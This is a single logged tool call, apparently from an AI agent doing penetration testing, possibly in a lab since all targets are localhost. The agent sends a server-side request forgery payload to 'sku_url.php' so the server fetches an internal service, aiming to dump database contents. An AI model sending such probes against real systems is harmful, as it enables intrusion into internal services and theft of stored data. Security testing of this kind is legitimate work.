# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 探测内部API数据库导出端点与根路径文档

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否返回数据库内容或API完整文档","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"探测内部API数据库导出端点与根路径文档","identifier":"ssrf_internal_db_dump_probe","next_movements":[]}
```

